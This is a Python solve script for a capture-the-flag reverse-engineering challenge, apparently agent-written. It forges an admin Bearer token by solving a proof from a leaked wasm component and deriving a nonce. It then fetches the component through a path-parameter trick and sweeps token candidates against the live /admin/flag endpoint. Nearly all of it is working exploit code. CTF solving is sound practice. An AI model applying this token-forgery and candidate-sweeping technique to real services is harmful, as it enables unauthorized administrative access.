#!/usr/bin/env python3
"""
Confused Component - Rev :: full Bearer-token builder.

Assembles the `Authorization: Bearer <token>` for GET /admin/flag:

    token = base64url( json.dumps({"admin_payload": AP, "proof": PROOF},
                                  separators=(",",":")) )   # no '=' padding

    AP    = json.dumps({ <verbatim /api/info fields>, "nonce": NONCE, "proof": PROOF },
                       separators=(",",":"))                # server key order
    PROOF = ENCODE( 16 RAW bytes solved from CCVM(digest) over AP's bytes[0..46] )
    NONCE = ENCODE( sha256(f"{team}:{server_time}").digest()[:16] )   # 16 raw bytes

  PROOF/NONCE are 16 RAW bytes each; the server DECODES the JSON string (base64 /
  base64url / hex) back to 16 raw bytes before use. Encoding a 16-byte value gives
  a 22-24 char (b64) or 32 char (hex) string -- NOT a 16-char string. (The prior
  builder emitted a 16-char base64url proof placed verbatim; the server b64-decoded
  it to only 12 bytes -> len!=16 -> verify() false -> 403. That was the bug.)

Key facts recovered / used:
  * /api/info returns compact-canonical JSON, keys already sorted:
      auth_engine, component, preview_handlers, server_time, team
  * admin_payload = those fields verbatim + nonce + proof, in that insertion order.
    The proof/nonce fields sit well past byte 47, so the 16 payload bytes the CCVM
    reads (all offsets < 47) live inside auth_engine/component and are independent
    of the proof value -> no fixed point. build_candidate() still does one
    stub->final consistency check to be safe.
  * The CCVM digest is a PER-INSTANCE secret embedded in the leaked component, so
    the live wasm must be re-fetched per instance and re-parsed.

OFFLINE this script self-verifies the proof against the CCVM relation. It cannot
capture the live flag (no local vault). Run with --base-url on the live instance
to fetch /api/info + the leaked component and hit /admin/flag.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import re
from collections import OrderedDict
from pathlib import Path
from typing import Any

from ccvm_proof import parse_ccvm, solve_proof, verify, ccvm_lhs, ALU_VARIANTS, _lhs_factory

FLAG_RE = re.compile(r"NHNC\{[^}\r\n]{1,240}\}")


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def compact(obj: Any) -> bytes:
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


# ---------------------------------------------------------------------------
# Encoders for a 16 RAW-byte value -> JSON string. The server decodes back to
# raw bytes; the exact codec is the one live residual, so we sweep them
# (primary first). raw-latin1 is intentionally NOT here: control bytes 0x00-0x1f
# are illegal in a JSON string, so a raw-byte proof cannot be embedded verbatim.
# ---------------------------------------------------------------------------
ENCODINGS: "OrderedDict[str, Any]" = OrderedDict([
    ("b64std",   lambda b: base64.b64encode(b).decode("ascii")),            # 24 chars, '=' pad
    ("b64u",     lambda b: base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")),  # 22, no pad
    ("b64u_pad", lambda b: base64.urlsafe_b64encode(b).decode("ascii")),    # 24 chars, '=' pad
    ("hex",      lambda b: b.hex()),                                        # 32 chars
])


# ---------------------------------------------------------------------------
# Deterministic nonce derivation from (team, server_time).
# Primary hypothesis first; the rest are bounded live fallbacks.
# ---------------------------------------------------------------------------
def nonce_candidates(team: str, server_time: int) -> list[tuple[str, str]]:
    t, s = str(team), str(server_time)
    materials = [
        ("team:time",  f"{t}:{s}"),
        ("teamtime",   f"{t}{s}"),
        ("time:team",  f"{s}:{t}"),
        ("team|time",  f"{t}|{s}"),
        ("team-time",  f"{t}-{s}"),
    ]
    out: list[tuple[str, str]] = []
    seen: set[str] = set()

    def add(label: str, v: str) -> None:
        if v not in seen:
            seen.add(v)
            out.append((label, v))

    # OPERATOR HINT (2026-07-05): nonce = sha256(f"{team_id}:{server_time}").digest()[:16]
    # i.e. the first 16 RAW bytes. Try that value FIRST in its plausible JSON-string encodings.
    import base64 as _b64
    _h16 = hashlib.sha256(f"{t}:{s}".encode()).digest()[:16]
    add("OP_digest16_latin1", _h16.decode("latin-1"))                       # raw bytes as JSON string
    add("OP_digest16_hex", _h16.hex())                                      # 32 hex chars
    add("OP_digest16_b64u", _b64.urlsafe_b64encode(_h16).decode().rstrip("="))
    add("OP_digest16_b64", _b64.b64encode(_h16).decode())
    add("OP_digest16_b64u_pad", _b64.urlsafe_b64encode(_h16).decode())

    for lab, m in materials:
        h = hashlib.sha256(m.encode()).digest()
        add(f"sha256({lab})[:16]hex", h.hex()[:16])   # PRIMARY
        add(f"sha256({lab})hex", h.hex())
        add(f"sha256({lab})[:32]hex", h.hex()[:32])
        add(f"sha256({lab})b64u[:16]", b64u(h)[:16])
        add(f"sha256({lab})b64u", b64u(h))
    for lab, m in materials[:3]:
        add(f"md5({lab})hex", hashlib.md5(m.encode()).hexdigest())
        add(f"md5({lab})[:16]hex", hashlib.md5(m.encode()).hexdigest()[:16])
    return out


def raw_nonce(team: str, server_time: int) -> bytes:
    """OPERATOR-CONFIRMED: nonce = sha256(f'{team}:{server_time}').digest()[:16]."""
    return hashlib.sha256(f"{team}:{server_time}".encode()).digest()[:16]


def admin_payload(info: OrderedDict, nonce: str, proof: str) -> OrderedDict:
    ap = OrderedDict(info)          # verbatim /api/info fields, in order
    ap["nonce"] = nonce
    ap["proof"] = proof
    return ap


def build_candidate(info: OrderedDict, ccvm, encoding: str = "b64std",
                    variant: str = "xor_add_rol",
                    nonce_raw: bytes | None = None) -> dict:
    """Build one Authorization candidate.

    Solves 16 RAW proof bytes for the CCVM(digest) relation over the admin_payload
    byte prefix, then encodes BOTH the nonce (16 raw bytes) and the proof (16 raw
    bytes) with the SAME `encoding` (server has one bytes-decoder). Only payload
    bytes 0..46 (the constant prefix) enter the CCVM, so the encoded proof/nonce
    string lengths never disturb the solved relation.
    """
    enc = ENCODINGS[encoding]
    team, st = str(info["team"]), int(info["server_time"])
    if nonce_raw is None:
        nonce_raw = raw_nonce(team, st)
    nonce_text = enc(nonce_raw)

    # 1) serialize with an empty proof stub to fix the payload byte layout
    stub_bytes = compact(admin_payload(info, nonce_text, ""))
    proof = solve_proof(stub_bytes, ccvm, variant=variant, alphabet=None)  # 16 RAW bytes
    proof_text = enc(proof)
    # 2) reserialize with the real (encoded) proof and confirm the VM still passes
    ap = admin_payload(info, nonce_text, proof_text)
    ap_bytes = compact(ap)
    f_lhs = _lhs_factory(*ALU_VARIANTS[variant])
    ok = verify(ap_bytes, proof, ccvm, f_lhs)
    token = b64u(compact(OrderedDict([("admin_payload", ap), ("proof", proof_text)])))
    return {
        "encoding": encoding, "variant": variant,
        "nonce": nonce_text, "nonce_hex": nonce_raw.hex(),
        "proof": proof_text, "proof_hex": proof.hex(),
        "admin_payload_json": ap_bytes.decode(),
        "token": token, "authorization": "Bearer " + token,
        "verified_offline": ok,
    }


def build_token(api_info_json: str | bytes | dict, team_id: str | None = None,
                wasm_path: str | None = None, wasm_bytes: bytes | None = None,
                nonce: str | None = None, variant: str = "xor_add_rol") -> dict:
    """Primary entry point. Returns the primary candidate dict (see build_candidate).

    api_info_json : the raw /api/info body (str/bytes/dict).
    team_id       : overrides info['team'] if given.
    wasm_bytes / wasm_path : the leaked auth_component.wasm (for the digest).
    nonce         : force a nonce; else the primary deterministic derivation.
    """
    if isinstance(api_info_json, (str, bytes)):
        info = json.loads(api_info_json, object_pairs_hook=OrderedDict)
    else:
        info = OrderedDict(api_info_json)
    if team_id is not None:
        info["team"] = team_id
    if wasm_bytes is None:
        wasm_bytes = Path(wasm_path).read_bytes()
    ccvm = parse_ccvm(wasm_bytes)
    team, st = str(info["team"]), int(info["server_time"])
    # nonce is the operator-confirmed 16 raw bytes; --nonce (hex) can override the raw value.
    nraw = bytes.fromhex(nonce) if nonce else raw_nonce(team, st)
    return build_candidate(info, ccvm, encoding="b64std", variant=variant, nonce_raw=nraw)


# ---------------------------------------------------------------------------
def _live(base_url: str, out: Path, max_cand: int) -> int:
    import time
    import urllib.request
    import urllib.error

    def get(path, headers=None, timeout=10):
        req = urllib.request.Request(base_url.rstrip("/") + path,
                                     headers=headers or {"User-Agent": "gpt03/1.0"})
        try:
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return r.status, dict(r.headers.items()), r.read(1_000_000)
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers.items()), e.read(1_000_000)
        except Exception as e:
            return None, {}, f"{type(e).__name__}: {e}".encode()

    st, _, body = get("/api/info")
    assert st == 200, f"/api/info -> {st}"
    info = json.loads(body, object_pairs_hook=OrderedDict)
    st, _, wasm = get("/assets/manual.css;name=auth;handler=component")
    assert st == 200 and wasm[:4] == b"\x00asm", "component fetch failed"
    ccvm = parse_ccvm(wasm)

    team, stime = str(info["team"]), int(info["server_time"])
    results, flag = [], ""
    # Sweep (encoding x ALU-variant), primary first. Encoding sets BOTH nonce+proof
    # codec (server has one bytes-decoder); the nonce VALUE is fixed (operator).
    combos = [(enc, var) for enc in ENCODINGS for var in ALU_VARIANTS]
    for i, (enc, var) in enumerate(combos[:max_cand]):
        try:
            cand = build_candidate(info, ccvm, encoding=enc, variant=var)
        except Exception as e:
            results.append({"i": i, "err": str(e)}); continue
        st2, hd, bd = get("/admin/flag", headers={"Authorization": cand["authorization"],
                                                   "User-Agent": "gpt03/1.0"})
        text = (bd.decode("utf-8", "replace") if isinstance(bd, bytes) else str(bd))
        found = [f for f in FLAG_RE.findall(text + " " + " ".join(hd.values()))
                 if "p4th_1s_n0t_4lw4ys" not in f]
        results.append({"i": i, "encoding": enc, "variant": var, "status": st2,
                        "verified_offline": cand.get("verified_offline"),
                        "flags": found, "body": text[:200]})
        if found:
            flag = found[0]; break
        time.sleep(0.05)
    out.write_text(json.dumps({"flag": flag, "results": results}, indent=2))
    print(json.dumps({"flag": flag, "tried": len(results)}, indent=2))
    return 0 if flag else 1


def main() -> int:
    here = Path(__file__).resolve().parent
    ap = argparse.ArgumentParser()
    ap.add_argument("--api-info", type=Path, default=here / "api_info_sample.json")
    ap.add_argument("--wasm", type=Path, default=here / "auth_component.wasm")
    ap.add_argument("--base-url", help="live instance; enables fetch + /admin/flag")
    ap.add_argument("--nonce")
    ap.add_argument("--variant", default="xor_add_rol", choices=list(ALU_VARIANTS))
    ap.add_argument("--max-candidates", type=int, default=60)
    ap.add_argument("--out", type=Path, default=here / "tokens.json")
    args = ap.parse_args()

    if args.base_url:
        return _live(args.base_url, args.out, args.max_candidates)

    info = json.loads(args.api_info.read_text(), object_pairs_hook=OrderedDict)
    cand = build_token(info, wasm_bytes=args.wasm.read_bytes(),
                       nonce=args.nonce, variant=args.variant)
    print(json.dumps(cand, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
